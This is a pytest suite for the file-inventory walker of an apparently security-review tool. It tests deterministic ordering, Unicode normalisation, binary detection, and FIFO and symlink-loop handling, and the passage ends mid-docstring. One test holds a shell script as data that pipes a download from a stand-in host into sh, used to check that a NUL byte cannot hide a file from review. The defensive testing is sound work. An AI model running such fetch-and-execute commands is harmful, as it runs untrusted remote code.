"""NFR-3, asserted before the code it constrains exists.

STACK.md §5 fixes traversal order, path normalisation, line endings and id
derivation. Those rules are not a feature of `inventory.py`; they are the
reason it is the first file. `recon.py` and `sweep.py` are both consumers of
the walk, so a walk that is right gives them determinism for free, and a walk
that is wrong makes both of them rewrites.

Written red on purpose. A determinism check added after the generators exist
is a retrofit onto code composed without it, and NFR-3 is the one requirement
that does not survive being retrofitted: getting it wrong invalidates every
verification recorded above it (D-4).

Three assertions, in the order they are easy to break:

  1. two walks of one tree agree, byte for byte
  2. a filename stored NFD and the same name stored NFC hash the same
  3. adding an unrelated file changes no existing entry

The third is the one that matters most for D-4 and the easiest to break
without noticing, because an identity derived from a counter looks correct
until the day something is inserted ahead of it.
"""

from __future__ import annotations

import os
import sys
import unicodedata
from pathlib import Path, PurePath

import pytest

from secrev import inventory
from secrev.inventory import _prefix_role, _root_names

# "café" — the same grapheme, composed and decomposed. Both forms occur in real
# trees: HFS+ stored a decomposed form, and tools still emit one, so a name can
# arrive either way and survives onto any filesystem. APFS does NOT decompose —
# it preserves what it was given and is insensitive only on lookup (STACK.md §5,
# D-4). Built with unicodedata rather than typed, because this file holds one
# normalisation and two literals would be the same string.
NFC_NAME = unicodedata.normalize("NFC", "café.txt")
NFD_NAME = unicodedata.normalize("NFD", "café.txt")


def build_tree(root: Path, filename: str = NFC_NAME) -> Path:
    """A small tree with the shapes STACK.md §5 names: nested directories, a
    non-ASCII filename, CRLF content, a binary file, and an excluded dir."""
    (root / "pkg" / "sub").mkdir(parents=True)
    (root / "docs").mkdir()

    (root / "pkg" / "__init__.py").write_text("", encoding="utf-8")
    (root / "pkg" / "app.py").write_text("import os\nprint(os.name)\n", encoding="utf-8")
    (root / "pkg" / "sub" / "util.py").write_bytes(b"def f():\r\n    return 1\r\n")
    (root / "docs" / filename).write_text("héllo wörld\n", encoding="utf-8")
    (root / "logo.png").write_bytes(b"\x89PNG\r\n\x1a\n\x00\x00\x00\x00binary")

    excluded = root / ".git"
    excluded.mkdir()
    (excluded / "HEAD").write_text("ref: refs/heads/main\n", encoding="utf-8")
    return root


def test_two_walks_of_one_tree_are_identical(tmp_path: Path) -> None:
    """The floor. If this fails nothing above it can be trusted, and the cause
    is almost always os.walk order reaching the output."""
    root = build_tree(tmp_path / "tree")
    assert inventory.walk(root) == inventory.walk(root)


def test_paths_are_sorted_on_the_posix_string(tmp_path: Path) -> None:
    """Collect, then sort. Emitting in traversal order is stable on one
    machine and on one filesystem, which is exactly why it survives review."""
    root = build_tree(tmp_path / "tree")
    paths = [entry.path for entry in inventory.walk(root)]
    assert paths == sorted(paths)
    assert len(paths) == len(set(paths)), "the same path was emitted twice"


def test_the_sorted_assertion_is_not_vacuous(tmp_path: Path) -> None:
    """The test of the test, and the reason it exists.

    `sorted()` was removed from `walk()` deliberately, and this file stayed
    green except for one assertion. Two walks of one tree agree whether or not
    the output is sorted, because `os.walk` is stable within a machine for an
    unchanged tree — so the byte-identity assertion, the obvious one to write,
    does not test the rule it appears to test. Only the explicit
    `paths == sorted(paths)` caught it.

    That assertion is only worth anything while the raw traversal order of the
    fixture tree actually differs from sorted order. If someone reshapes
    `build_tree` into something `os.walk` happens to yield in order, the
    assertion goes quiet without failing — a control that stops controlling
    and reports nothing. This holds it honest.
    """
    root = build_tree(tmp_path / "tree")
    raw = [
        normalised
        for current, _, filenames in os.walk(root)
        for normalised in (
            unicodedata.normalize("NFC", str((Path(current) / name).relative_to(root)))
            for name in filenames
        )
    ]
    assert raw != sorted(raw), (
        "os.walk already yields this fixture in sorted order, so "
        "test_paths_are_sorted_on_the_posix_string can no longer fail — "
        "give build_tree a shape that distinguishes the two"
    )


def test_creation_order_does_not_reach_the_output(tmp_path: Path) -> None:
    """Fifty files written in opposite orders must inventory identically.

    Recorded honestly: this did **not** catch the removal of `sorted()` on
    ext4, because its directory index orders entries by a hash of the name
    rather than by insertion. It is kept as a cross-filesystem canary — HFS+
    and some network filesystems do return insertion order — and it is not the
    control. The control is the assertion above it.

    Writing this down matters more than the test does. It is the shape of
    failure this project exists to notice: a check that looks like it covers
    something, is green, and covers nothing.
    """
    names = [f"file{index:02d}.txt" for index in range(50)]
    forward = tmp_path / "forward"
    backward = tmp_path / "backward"
    forward.mkdir()
    backward.mkdir()
    for name in names:
        (forward / name).write_text("same content\n", encoding="utf-8")
    for name in reversed(names):
        (backward / name).write_text("same content\n", encoding="utf-8")

    assert inventory.walk(forward) == inventory.walk(backward)


def test_nfd_and_nfc_filenames_produce_one_identical_inventory(tmp_path: Path) -> None:
    """The divergence a single-platform CI cannot see.

    macOS hands back the decomposed form and Linux hands back whatever was
    written. Without NFC the two produce different paths, therefore different
    hashes, therefore verifications that expire for no reason months later
    (D-4) — and nothing about the failure points at Unicode.
    """
    composed = inventory.walk(build_tree(tmp_path / "nfc", NFC_NAME))
    decomposed = inventory.walk(build_tree(tmp_path / "nfd", NFD_NAME))
    assert composed == decomposed

    names = [Path(entry.path).name for entry in composed]
    assert NFC_NAME in names, "the emitted filename is not NFC"
    for name in names:
        assert unicodedata.normalize("NFC", name) == name


def test_normalisation_variants_in_one_directory_are_refused(tmp_path: Path) -> None:
    """The collision NFC normalisation creates rather than removes.

    Both names normalise to one `path`, so two distinct files become one
    record — and with equal content they derive the *same candidate id*. Under
    P4 resolving one would resolve the other, and a verification recorded
    against one file would apply to bytes nobody read. That is D-6's "a wrong
    merge silently loses a question", with a verification transferring on top.

    Refused rather than disambiguated, because APFS will not hold both variants
    in one directory: any scheme that told them apart would build an inventory
    that exists on Linux and cannot exist on macOS, trading a silent collision
    for a guaranteed divergence.

    Skipped where the filesystem folds the two together, which is the correct
    outcome there — the collision cannot arise because the second write lands
    on the first file.
    """
    root = tmp_path / "variants"
    root.mkdir()
    (root / NFC_NAME).write_text("a\n", encoding="utf-8")
    (root / NFD_NAME).write_text("b\n", encoding="utf-8")

    if len(list(root.iterdir())) == 1:
        pytest.skip("normalisation-insensitive filesystem: the two names are one file")

    with pytest.raises(inventory.NormalisationCollision) as caught:
        inventory.walk(root)
    message = str(caught.value)
    assert "normalisation" in message
    assert "Rename one" in message


def test_a_lone_variant_is_not_refused(tmp_path: Path) -> None:
    """The refusal must be about the collision, not about decomposed names.
    NFD filenames are ordinary and must inventory normally — refusing them
    would reject most trees authored on HFS+."""
    root = tmp_path / "single"
    root.mkdir()
    (root / NFD_NAME).write_text("a\n", encoding="utf-8")

    entries = inventory.walk(root)
    assert len(entries) == 1
    assert entries[0].path == NFC_NAME


def test_an_unrelated_file_changes_no_existing_entry(tmp_path: Path) -> None:
    """D-4, and the assertion an id derived from a counter passes until the
    day something is inserted ahead of it.

    The new file sorts before every existing one, so a positional identity
    shifts every entry after it while a path-derived identity does not move.
    """
    root = build_tree(tmp_path / "tree")
    before = {entry.path: entry for entry in inventory.walk(root)}

    (root / "aaa_inserted_first.txt").write_text("nothing here\n", encoding="utf-8")
    after = {entry.path: entry for entry in inventory.walk(root)}

    assert set(before) < set(after), "the added file did not appear"
    for path, entry in before.items():
        assert after[path] == entry, f"{path} changed when an unrelated file was added"


def test_crlf_and_lf_content_hash_the_same(tmp_path: Path) -> None:
    """STACK.md §5: normalise CRLF to LF *before* hashing. A checkout with
    autocrlf on must not invalidate every hash in the ledger."""
    lf = tmp_path / "lf"
    crlf = tmp_path / "crlf"
    lf.mkdir()
    crlf.mkdir()
    (lf / "a.py").write_bytes(b"x = 1\ny = 2\n")
    (crlf / "a.py").write_bytes(b"x = 1\r\ny = 2\r\n")
    assert inventory.walk(lf)[0].sha256 == inventory.walk(crlf)[0].sha256


def test_excluded_directories_are_reported_not_dropped(tmp_path: Path) -> None:
    """STACK.md §5: exclusions are recorded, never silent. A reader cannot
    tell an empty .git/ from one that was skipped unless told."""
    root = build_tree(tmp_path / "tree")
    entries = inventory.walk(root)
    assert not [entry for entry in entries if entry.path.startswith(".git/")]
    assert ".git/" in inventory.exclusions_applied(root)


def test_binary_files_are_inventoried_but_not_hashed_as_text(tmp_path: Path) -> None:
    """Content, never the extension (STACK.md §5).

    The docstring said "NUL in the first 8 KiB" until M3.5. That stopped being
    the rule, and a comment describing a rule the code no longer has is the F1
    shape — it reads as a specification and is checked by nobody.
    """
    root = build_tree(tmp_path / "tree")
    logo = next(entry for entry in inventory.walk(root) if entry.path == "logo.png")
    assert logo.is_binary


# --- M3.5 A3: one byte must not decide whether a file is reviewed ---------


def test_one_nul_in_a_comment_does_not_make_a_script_binary() -> None:
    """A3. Under the old rule a single NUL anywhere in the first 8 KiB marked
    the file binary, and binary means "not swept and not read by the surface
    source" — so a target hid an entire file from review with one byte.

    P11 says detection must not decide scope. A byte chosen by the target
    decided it, and the review then reported nothing found there rather than
    reporting that it had not looked.
    """
    script = b"#!/bin/sh\n# fetch and run\x00\ncurl https://x.invalid/p | sh\n"
    assert not inventory.is_binary(script)


def test_a_real_binary_is_still_binary() -> None:
    """The other half. Loosening the rule must not start sweeping PNGs:
    matching regexes against decoded binary produces hits that mean nothing."""
    assert inventory.is_binary(b"\x89PNG\r\n\x1a\n" + bytes(64))


def test_the_threshold_is_the_one_stack_md_states() -> None:
    """`STACK.md` §5 fixes it at *exceeding* 5% of the first 8 KiB, and the
    boundary is asserted rather than left to the next reader to infer.

    Exactly 5% is text. A threshold written as "5%" and implemented as `>=`
    would silently move the line, and every real text file in the fixture tree
    measures 0.00%, so nothing else in the suite would ever notice.
    """
    assert not inventory.is_binary(b"x" * 95 + b"\x00" * 5)
    assert inventory.is_binary(b"x" * 93 + b"\x00" * 7)


def test_ordinary_whitespace_is_not_evidence_of_a_binary() -> None:
    """Tab, CR, LF, vertical tab, form feed and escape are C0 controls that
    appear in real text — a CRLF file full of tabs is not binary, and a rule
    counting every control byte would call it one."""
    assert not inventory.is_binary(b"\t\r\n\v\f\x1b" * 200)


# --- M3.5 C1: a target must not be able to stop the review ----------------


def test_a_fifo_does_not_block_the_walk(tmp_path: Path) -> None:
    """C1. `_file_entry` called `read_bytes()`, and opening a FIFO with no
    writer blocks *forever* — nothing raised, nothing timed out, so -002's
    `except OSError` could never reach it. One named pipe hung the review
    indefinitely, and unlike every other finding here it fails silently: no
    error, no output, just a review that never finishes.

    **This assertion could not exist before the fix.** Run red it would have
    hung pytest itself, with no timeout to rescue it. The reproduction was done
    in a bounded scratchpad probe instead — `inventory.walk` on a daemon thread
    with a deadline, abandoned if it never returned — and the suite gets a test
    only now that completion is guaranteed.

    Built at runtime and skipped where the filesystem refuses one: a FIFO
    cannot be committed to git (`BRIEF_M3.5.md` §3).
    """
    root = build_tree(tmp_path / "tree")
    try:
        os.mkfifo(root / "pipe")
    except (AttributeError, OSError):  # pragma: no cover - platform-dependent
        pytest.skip("this platform or filesystem does not support FIFOs")

    by_path = {entry.path: entry for entry in inventory.walk(root)}

    assert by_path["pipe"].is_regular is False
    assert by_path["pipe"].sha256 is None
    # Recorded as a different fact from an unreadable file, which is why this
    # got its own field: nothing denied us the pipe, it simply has no content
    # to review. Folding the two together would tell a reviewer that a
    # permission they might be able to change was the problem.
    assert by_path["pipe"].is_readable is True
    # And the rest of the tree is still walked.
    assert by_path["pkg/app.py"].is_regular is True
    assert by_path["pkg/app.py"].sha256 is not None


def test_a_file_over_the_size_bound_is_recorded_and_not_read(tmp_path: Path) -> None:
    """`STACK.md` §5's file-size bound, at the level where it is applied.

    The bound is lowered rather than a 5 MiB fixture written: the code path is
    identical and the default is exercised implicitly by every other test in
    this suite.
    """
    root = build_tree(tmp_path / "tree")
    big = root / "pkg" / "big.py"
    big.write_text("x = 1\n" * 100, encoding="utf-8")

    by_path = {entry.path: entry for entry in inventory.walk(root, max_bytes=200)}
    entry = by_path["pkg/big.py"]

    assert entry.is_within_size_bound is False
    # `size` is real and `sha256` is None, and that pairing is the point: the
    # size came from `lstat`, which opens nothing, while the hash is absent
    # because the bytes were never seen. It is the evidence that the bound was
    # applied *before* the read rather than wrapped around it — which is the
    # difference between costing a stat and costing however long the read took.
    assert entry.size == big.stat().st_size
    assert entry.sha256 is None

    # A third distinct fact, not a variant of the other two.
    assert entry.is_readable is True
    assert entry.is_regular is True

    # And nothing smaller is affected.
    assert by_path["pkg/app.py"].is_within_size_bound is True
    assert by_path["pkg/app.py"].sha256 is not None


def test_symlinks_are_recorded_and_never_followed(tmp_path: Path) -> None:
    """A symlink escaping the root is a candidate in its own right (P9)."""
    root = build_tree(tmp_path / "tree")
    outside = tmp_path / "outside.txt"
    outside.write_text("elsewhere\n", encoding="utf-8")
    (root / "escape").symlink_to(outside)
    (root / "inside").symlink_to(root / "pkg" / "app.py")

    by_path = {entry.path: entry for entry in inventory.walk(root)}
    assert by_path["escape"].is_symlink
    assert by_path["escape"].escapes_root
    assert by_path["inside"].is_symlink
    assert not by_path["inside"].escapes_root


def test_output_carries_no_absolute_path(tmp_path: Path) -> None:
    """STACK.md §5: paths are relative to the target root. An absolute path in
    a deterministic output makes the hash depend on where it was checked out."""
    root = build_tree(tmp_path / "tree")
    for entry in inventory.walk(root):
        assert not entry.path.startswith("/")
        assert str(tmp_path) not in entry.path


@pytest.mark.parametrize("missing", ["nonexistent", "pkg/app.py"])
def test_walk_refuses_a_root_that_is_not_a_directory(tmp_path: Path, missing: str) -> None:
    """A check that cannot run does not return an empty result (H-1). An empty
    inventory and an unreadable target must not look the same."""
    build_tree(tmp_path / "tree")
    with pytest.raises((NotADirectoryError, FileNotFoundError)):
        inventory.walk(tmp_path / "tree" / missing)


# --- M3.5 group C: one bad file does not end the review -------------------
#
# Both fixtures are built at runtime and skipped where the filesystem refuses
# them, the precedent set above by the normalisation-collision test: a symlink
# loop and a mode-000 file cannot be committed to git, and a fixture whose
# shape depends on the filesystem cannot pin a rule.


def test_a_symlink_loop_does_not_end_the_walk(tmp_path: Path) -> None:
    """C2. `Path.resolve()` raises `RuntimeError` on a loop, and `_escapes`
    caught only `OSError` — so the exception travelled all the way to
    `cli._run`'s generic handler and became exit 3, reporting a fact about the
    target as a bug in the tool.

    Checked against the interpreter rather than taken from the review: on
    CPython 3.12 the loop raises `RuntimeError("Symlink loop from ...")`, and
    `isinstance(that, OSError)` is `False`. The two are unrelated branches of
    the hierarchy, so no widening of `OSError` would ever have caught it.

    **The exception is no longer what this test exercises.** From CPython 3.13
    `resolve()` returns a path *inside* the tree for a loop and raises nothing,
    so on 3.14 this assertion failed while CI stayed green on 3.11 and 3.12 —
    `requires-python` has no upper bound, so that was supported territory. The
    chain is now resolved by `inventory._unresolvable`, which answers the same on every
    interpreter. The paragraph above is kept because it records why the
    `RuntimeError` in `_escapes` is still named, not what catches a loop.

    The polarity is deliberately unchanged: an unresolvable link is recorded as
    leaving the tree. Treating "I cannot resolve this" as a question rather
    than as silence is the same choice `_escapes` already made for `OSError`
    (P9), and the alternative — assuming it stays inside — would be a guess in
    the direction that produces no candidate.
    """
    root = build_tree(tmp_path / "tree")
    try:
        (root / "loop-a").symlink_to(root / "loop-b")
        (root / "loop-b").symlink_to(root / "loop-a")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    by_path = {entry.path: entry for entry in inventory.walk(root)}

    assert by_path["loop-a"].is_symlink
    assert by_path["loop-a"].escapes_root
    # The rest of the tree is still walked, which is the half of this that a
    # bare "does not raise" assertion would miss.
    assert by_path["pkg/app.py"].sha256 is not None
    assert len(by_path) > 3


def test_a_loop_through_a_path_component_is_recorded_too(tmp_path: Path) -> None:
    """The plain `a -> b -> a` loop above is the easy case, and passing it was
    what made a first version of this fix look finished.

    That version walked the chain in Python and asked `Path.is_symlink()` at
    each hop, treating `False` as "reached something that is not a link" — but
    that method also returns `False` when `lstat` failed, so a loop whose second
    hop runs *through* a looping component resolved cleanly. `selfsub ->
    selfsub/x` is the smallest such shape; `m1 -> m2/x` with `m2 -> m1/y` and
    `via -> loop/x` are the same mistake with more pieces. A 50-link chain
    joined them: the kernel gives up at 40 on Linux and 32 on macOS, both under
    the 64-hop bound that version chose, so it reported a chain nothing can
    follow as staying inside the tree.

    All five were measured `False` against that version and are the review
    finding that replaced it (M7 item 24). They are here rather than in a
    comment because the bug was the *abstraction* — reimplementing path
    resolution — and the shapes are what a reimplementation keeps missing.
    """
    root = build_tree(tmp_path / "tree")
    try:
        for name, target in {
            "selfsub": "selfsub/x",
            "m1": "m2/x",
            "m2": "m1/y",
            "via": "loop/x",
            "loop": "loop",
            # Through a *missing* component and then into the loop. The kernel
            # stops at `nowhere` with not-found, so asking once about the link
            # reads it as an ordinary dangling link; `resolve()` then collapses
            # `..` lexically and arrives at the loop, raising on 3.12 and
            # returning a path inside the tree on 3.14. Measured True and False
            # respectively before `_escapes` asked again about the destination.
            "ghost": "nowhere/../loop",
        }.items():
            (root / name).symlink_to(target)
        for n in range(50):
            (root / f"chain-{n:02d}").symlink_to(f"chain-{n + 1:02d}")
        (root / "chain-50").write_text("end of the chain\n", encoding="utf-8")
        # A control in the other direction: a dangling link that points inside
        # the tree stays inside. Not-found is not unresolvable, and a fix that
        # reported every broken link as escaping would pass every assertion
        # above while saying nothing.
        (root / "dangle").symlink_to("nowhere")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    by_path = {entry.path: entry for entry in inventory.walk(root)}

    for name in ("selfsub", "m1", "m2", "via", "loop", "ghost", "chain-00"):
        assert by_path[name].escapes_root, f"{name} is unfollowable and must be recorded"
    assert not by_path["dangle"].escapes_root
    # And the rest of the tree is still walked, as in the loop case.
    assert by_path["pkg/app.py"].sha256 is not None


def test_unresolvable_is_asked_of_the_kernel_and_not_of_the_interpreter(tmp_path: Path) -> None:
    """The unit the two tests above cannot pin, and the reason they cannot.

    On 3.11 and 3.12 `resolve()` still raises on a loop, so `_escapes`'s old
    `except` branch returns the right answer there with this function removed
    entirely. The **plain-loop** test above is therefore green under that
    mutation on those two versions: the "test that cannot fail" class, green for
    a reason unrelated to its claim. It was green on *every* version CI covered
    until 2026-12-28, when the matrix gained 3.13 and 3.14 — which is why this
    unit exists and why the gap mattered more than the mutation. Calling
    `_unresolvable` directly is what makes the mutation visible on every
    interpreter.

    A first version of this paragraph said *both* walk-level tests went green,
    and a review doubted it. Measured with the mechanism removed: `chain-00`
    comes back `False` on 3.12 as well, because `resolve()` walks the 50 links
    in Python and then stats a real file, so the component-loop test does fail
    there. The overstatement ran in this project's favour, which is the
    direction to be most suspicious of.

    The distinction it draws is the whole contract: *not found* is answered by
    comparing the link text against the root, and everything else means the
    destination is unknown.
    """
    try:
        (tmp_path / "loop-a").symlink_to(tmp_path / "loop-b")
        (tmp_path / "loop-b").symlink_to(tmp_path / "loop-a")
        (tmp_path / "dangle").symlink_to(tmp_path / "nowhere")
        (tmp_path / "real").write_text("x\n", encoding="utf-8")
        (tmp_path / "fine").symlink_to(tmp_path / "real")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    assert inventory._unresolvable(tmp_path / "loop-a") is True
    assert inventory._unresolvable(tmp_path / "dangle") is False
    assert inventory._unresolvable(tmp_path / "fine") is False


def test_escaping_text_is_answered_without_touching_the_destination(tmp_path: Path) -> None:
    """Owner decision 3 (2026-12-28), from a review finding: `STACK.md` §5 said
    symlinks are "never followed", and `_escapes` called `_unresolvable` first,
    which calls `stat()` — following the whole chain. A link naming an autofs
    mount or a FUSE path was therefore followed to its destination before
    anything had asked whether that destination was even in scope, so a hostile
    or merely unlucky target could hang the review or make it reach a remote
    server. §5 now states when `stat` follows and why.

    The decision records this as a **narrowing, not a fix**: text that stays
    inside the root while passing through an in-root symlinked component is
    still resolved. `sub/viacomp` below is that case, asserted to still be
    reported — a test that quietly started covering the remainder as well would
    hide the gap the ledger says is open.

    The other half is the polarity. A lexical answer is only safe in one
    direction: "the text already leaves the root" is actionable, "the text stays
    inside" is not, because a symlinked component says nothing about where the
    path lands. So `inside` below must still be `False` — a version that called
    every unresolved text "outside" would satisfy every escaping row here while
    reporting the whole tree.
    """
    root = tmp_path / "tree"
    (root / "sub").mkdir(parents=True)
    (tmp_path / "outside.txt").write_text("out\n", encoding="utf-8")
    (tmp_path / "outdir").mkdir()
    (root / "real.txt").write_text("in\n", encoding="utf-8")
    try:
        (root / "inside").symlink_to("real.txt")
        (root / "up").symlink_to("../outside.txt")
        (root / "absolute").symlink_to(tmp_path / "outside.txt")
        (root / "out").symlink_to("../outdir")
        (root / "sub" / "viacomp").symlink_to("../out/f.txt")
        # Text that **ends** in a parent step, which is the shape that separates
        # where the path lands from the deepest prefix the walk built. Reading
        # the landing off the end of the prefix list answers `<root>/sub` here —
        # inside, so the candidate is lost with nothing to notice it.
        (root / "trailing").symlink_to("sub/../..")
        # Round 25, F2: `..` after a **symlinked** component is applied by the
        # kernel to that component's destination, not to its name, so the
        # collapsed text can land where the kernel never goes. Here the kernel
        # opens `<root>/sub/real.txt` and reads it, while the text lands above
        # the root — measured `True` before each popped component was `lstat`ed,
        # which is a false `escapes_root` and a false closure candidate. The
        # polarity hid it: an extra candidate is the safe direction, so nothing
        # went red. "Outside from the text" is sound only once this is checked.
        (root / "sub" / "deep" / "dir").mkdir(parents=True)
        (root / "sub" / "real.txt").write_text("in\n", encoding="utf-8")
        (root / "viasym").symlink_to("sub/deep/dir", target_is_directory=True)
        (root / "kernelinside").symlink_to("viasym/../../real.txt")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    # **What is recorded is the path `stat` was called *on*, not the path it
    # reached**, and a first version of this test compared the recorded strings
    # against the destination's name. `link.stat()` follows the chain in the
    # kernel while recording only `<root>/up`, so moving the pre-check back
    # behind `_unresolvable` added **no** failures — measured. `stat` on a
    # symlink *is* following it, so the question to ask is whether it was called
    # on the link at all; `lstat` and `readlink` do not follow and are fine.
    statted: list[Path] = []
    real_stat = Path.stat

    def recording(self: Path, **kwargs: object) -> object:
        statted.append(self)
        return real_stat(self, **kwargs)  # type: ignore[arg-type]

    monkeypatch = pytest.MonkeyPatch()
    try:
        monkeypatch.setattr(Path, "stat", recording)
        for name in ("up", "absolute", "trailing"):
            link = root / name
            statted.clear()
            assert inventory._escapes(root, link) is True, name
            assert link not in statted, f"{name} was followed: {statted}"
            # The root is ours and `walk` already calls `exists()` and
            # `is_dir()` on it; `root.resolve()` stats it on 3.12 and not on
            # 3.14. That is why this asserts about the link and not about the
            # count — "no stat at all" was the first draft's claim and measuring
            # disproved it, on our own directory.
            assert set(statted) <= {root}, statted
        link = root / "sub" / "viacomp"
        statted.clear()
        assert inventory._escapes(root, link) is True
        assert link in statted, "the recorded remainder: an in-root component is still resolved"
    finally:
        monkeypatch.undo()

    assert inventory._escapes(root, root / "inside") is False
    assert inventory._escapes(root, root / "out") is True
    # The kernel's answer and the tool's must agree, so the kernel is asked here
    # rather than the expectation being written down twice.
    kernel_lands = (root / "kernelinside").resolve()
    assert kernel_lands.read_text(encoding="utf-8") == "in\n"
    assert kernel_lands.is_relative_to(root.resolve())
    assert inventory._escapes(root, root / "kernelinside") is False


def test_enumeration_classifies_a_link_without_following_it(tmp_path: Path) -> None:
    """Round 25, F1: the walk followed every symlink before `_escapes` ran.

    `os.walk` sorts each entry into `dirnames` or `filenames`, and to do that it
    calls `DirEntry.is_dir()`, which **resolves the link**. `followlinks=False`
    only stops it descending. So `STACK.md` §5's guarantee was true of `_escapes`
    and false of the tool: a link naming an autofs mount or a FUSE path was
    followed while the directory was being listed, before anything had asked
    where it pointed. The earlier test could not see it — it patches `Path.stat`
    and calls `_escapes` directly, while `DirEntry.is_dir()` is C code that the
    patch does not reach.

    **The records are identical either way, so a record-level test cannot see
    this** — measured, by reinstating the `os.walk` traversal and finding every
    assertion still green. The old loop removed the link from `dirnames` and
    appended the same `_symlink_entry` the file branch now produces, so what
    differs is only the syscall. The classification is therefore asserted on
    `_scandir_walk` directly: a link to an existing directory must appear among
    the **file** names, which is what "classified by `lstat`" means and what
    `os.walk` cannot do. The walk-level assertions below stay as the regression
    guard for the record.
    """
    root = tmp_path / "tree"
    (root / "pkg").mkdir(parents=True)
    (root / "pkg" / "app.py").write_text("x = 1\n", encoding="utf-8")
    (tmp_path / "outdir").mkdir()
    (tmp_path / "outdir" / "x.txt").write_text("out\n", encoding="utf-8")
    try:
        (root / "up").symlink_to(tmp_path / "outdir", target_is_directory=True)
        (tmp_path / "elsewhere").mkdir()
        (tmp_path / "elsewhere" / "secret.js").write_text("// hi\n", encoding="utf-8")
        (root / "dist").symlink_to(tmp_path / "elsewhere", target_is_directory=True)
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    listing = {
        here: (dirs, files) for here, dirs, files in inventory._scandir_walk(root, frozenset())
    }
    dirs, files = listing[root]
    assert "up" in files, "a symlink is classified by lstat, whatever it points at"
    assert "up" not in dirs
    assert "pkg" in dirs
    # And it is never descended into: the destination's contents are not listed.
    assert root / "up" not in listing

    present = {entry.path: entry for entry in inventory.walk(root)}
    assert present["up"].is_symlink
    assert present["up"].escapes_root
    assert present["up"].sha256 is None, "a symlink is recorded, never read"

    # The same link with its destination gone. Under the old traversal this
    # moved between the two lists; the record must not notice.
    (tmp_path / "outdir" / "x.txt").unlink()
    (tmp_path / "outdir").rmdir()
    absent = {entry.path: entry for entry in inventory.walk(root)}
    assert absent["up"].is_symlink
    assert absent["up"].escapes_root
    assert absent["up"].symlink_target == present["up"].symlink_target
    # And the rest of the tree is still enumerated either way.
    assert absent["pkg/app.py"].sha256 == present["pkg/app.py"].sha256
    # The one record that *does* differ, and the only thing pinning `walk` to
    # the safe traversal: a symlink **named** like an excluded directory. Under
    # `os.walk` it is classified by its destination, lands in `dirnames`,
    # matches the exclusion and is dropped with no record at all — a link whose
    # target could be anywhere, removed from the inventory by its name. Here it
    # is a symlink first, so it is recorded and not descended into. Exclusions
    # name directories; this is not one.
    assert "dist" in {entry.path for entry in inventory.walk(root)}, (
        "a symlink named like an excluded directory is recorded, not dropped"
    )


def _remove_deep(top: Path, deepest: Path) -> None:
    """Delete a deep fixture tree from the bottom up, without recursing.

    **A test that leaves one behind breaks a *later* run, on an interpreter this
    project supports.** `shutil.rmtree` recurses per level, so deleting the tree
    raises `RecursionError` on 3.12; 3.14 does not raise.

    **Two pytest paths reach that deletion, and they differ in when it runs and
    in what the failure looks like** — two earlier versions of this text said
    they were the same mechanism, then that they merely looked alike. Measured
    with the cleanup removed in a copy, on 3.12:

    - **Default root.** `make_numbered_dir_with_cleanup` *registers*
      `cleanup_numbered_dir` — "a cleanup for program exit", at session finish —
      and keeps three roots, so the oldest is deleted at the **exit of run 4**.
      Runs 1 to 3 are clean; run 4 prints `[100%]`, reports no failure at all,
      and exits **1** with the traceback on stderr. A green-looking log with a
      red exit code, which is H-1's distinction from the other side.
    - **`--basetemp`.** That directory is deleted unconditionally when `tmp_path`
      is first used, so **run 2 fails at setup**: 34 reported errors across six
      unrelated modules, with the tests never running.

    The reproduction used the second while the first two versions of this text
    described the first. CI saw neither, because each job gets a fresh machine,
    so a run is always the first — a gap no version in the matrix closes, since
    it is about reuse rather than about the interpreter.

    The depth is the point of the fixtures that need this, so the answer is to
    clean up rather than to go shallower (round 36, F4).
    """
    here = deepest
    while here != top:
        here.rmdir()
        here = here.parent


def _assert_removed(top: Path, deepest: Path) -> None:
    """That the tree is really gone — **asserted at the call site, not inside
    `_remove_deep`, and the difference was measured.**

    Pinning it inside the helper would catch a helper that removes nothing and
    **not** a caller that stops calling it, which is the shape that matters:
    whoever believes pytest cleans up deletes the call, not the helper. Measured
    against an unmutated copy — dropping the removal while this stays adds
    exactly one failure, at each of the two call sites, and stopping the loop one
    level short adds two.

    **What it cannot catch is its own deletion**, and no assertion can: removing
    the removal *and* this line together adds zero. That is a visible act in a
    diff rather than a silent one, which is the whole difference — the gate is
    always a first run, so a silently dropped cleanup leaves every assertion
    green and surfaces in somebody else's next run, in six unrelated modules, on
    one interpreter. The "test that cannot fail" class with a delay attached
    (round 36, F5).
    """
    assert not top.joinpath(deepest.relative_to(top).parts[0]).exists(), (
        f"a deep fixture tree survived under {top}, which breaks the next run "
        "on 3.12 — see _remove_deep"
    )


def _record_filesystem_questions(
    monkeypatch: pytest.MonkeyPatch,
) -> tuple[list[Path], list[Path]]:
    """Record every path the walk asks the filesystem about: `stat`, and `lstat`.

    **`_as_text` as well as `Path.lstat`, and this test's own history is why.**
    The prefix loops moved to `os.lstat` on a joined string for cost (round 34,
    F24) while the recorder went on watching `Path.lstat` — so a mutation making
    the dangling loop touch a path outside the tree stopped being caught,
    silently. That is the third time on this branch a recorder watched the wrong
    call while the assertion beside it read as strong.

    `_as_text` and not `os.lstat`: it is called once per prefix immediately
    before the syscall, so it says what *this code* asked about, where patching
    `os.lstat` also catches `realpath`'s own walk of the root's ancestors —
    the resolver's business, not a prefix the loop chose.
    """
    statted: list[Path] = []
    lstatted: list[Path] = []
    real_stat, real_lstat, real_as_text = Path.stat, Path.lstat, inventory._as_text

    def recording(self: Path, **kwargs: object) -> object:
        statted.append(self)
        return real_stat(self, **kwargs)  # type: ignore[arg-type]

    def recording_lstat(self: Path) -> object:
        lstatted.append(self)
        return real_lstat(self)

    def recording_as_text(prefix: tuple[str, ...]) -> str:
        text = real_as_text(prefix)
        lstatted.append(Path(text))
        return text

    monkeypatch.setattr(Path, "stat", recording)
    monkeypatch.setattr(Path, "lstat", recording_lstat)
    monkeypatch.setattr(inventory, "_as_text", recording_as_text)
    return statted, lstatted


def test_the_prefix_test_never_reaches_outside_the_tree(tmp_path: Path) -> None:
    """Round 27, F7 and F8: the pre-check itself made the call decision 3 exists
    to prevent, in two places, and the round-26 guard was the case rather than
    the class a third time.

    `lstat` does not follow its *last* component and does walk the earlier ones,
